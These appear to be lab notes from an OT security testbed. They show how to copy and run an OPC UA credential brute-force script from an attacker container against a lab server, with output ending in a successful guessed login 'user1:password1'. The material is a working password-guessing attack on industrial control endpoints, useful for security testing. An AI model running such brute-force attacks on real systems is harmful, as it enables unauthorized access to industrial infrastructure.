# copy scripts into container 
# run this command in the host, inside the '/attacker/custom-scripts' folder
docker cp opcua-bruteforce  ot-security-testbed-attacker-1:/custom-scripts/brute-force/opcua-bruteforce

# inside the attacker container, in '/custom-scripts/opcua-bruteforce' run the following
/opt/.venv/bin/python3 opcua-bruteforce.py -t opc.tcp://10.11.0.9:4840 -U users.txt -P passwords.txt -v

# Output
/opt/.venv/bin/python3 opcua-bruteforce.py -t opc.tcp://10.11.0.9:4840 -U users.txt -P passwords.txt -v
[i] Enumerating endpoints from opc.tcp://10.11.0.9:4840 ...
close_session but connection wasn't established
close_secure_channel was called but connection is closed
[i] Selected secure endpoint: opc.tcp://10.11.0.9:4840 | SignAndEncrypt/Basic256Sha256
[i] Using endpoint: opc.tcp://10.11.0.9:4840
[i] Security: Basic256Sha256/SignAndEncrypt
[i] Starting 16 attempts (concurrency=8)
/custom-scripts/brute-force/opcua-bruteforce/opcua-bruteforce.py:149: RuntimeWarning: coroutine 'Client.set_security_string' was never awaited
  client.set_security_string(secstr)
RuntimeWarning: Enable tracemalloc to get the object allocation traceback
[-] test:test -> User does not have permission to perform the requested operation.(BadUserAccessDenied)
[-] test:password1 -> User does not have permission to perform the requested operation.(BadUserAccessDenied)
[-] test:test -> User does not have permission to perform the requested operation.(BadUserAccessDenied)
[-] test:test -> User does not have permission to perform the requested operation.(BadUserAccessDenied)
[-] test:password1 -> User does not have permission to perform the requested operation.(BadUserAccessDenied)
[-] test:test -> User does not have permission to perform the requested operation.(BadUserAccessDenied)
[-] test:test -> User does not have permission to perform the requested operation.(BadUserAccessDenied)
[-] test:test -> User does not have permission to perform the requested operation.(BadUserAccessDenied)
[-] test:password1 -> User does not have permission to perform the requested operation.(BadUserAccessDenied)
[-] test:test -> User does not have permission to perform the requested operation.(BadUserAccessDenied)
[-] test:test -> User does not have permission to perform the requested operation.(BadUserAccessDenied)
[-] user1:test -> User does not have permission to perform the requested operation.(BadUserAccessDenied)
[-] user1:test -> User does not have permission to perform the requested operation.(BadUserAccessDenied)
[-] test:test -> User does not have permission to perform the requested operation.(BadUserAccessDenied)
[+] SUCCESS: user1:password1
[-] user1:test -> User does not have permission to perform the requested operation.(BadUserAccessDenied)




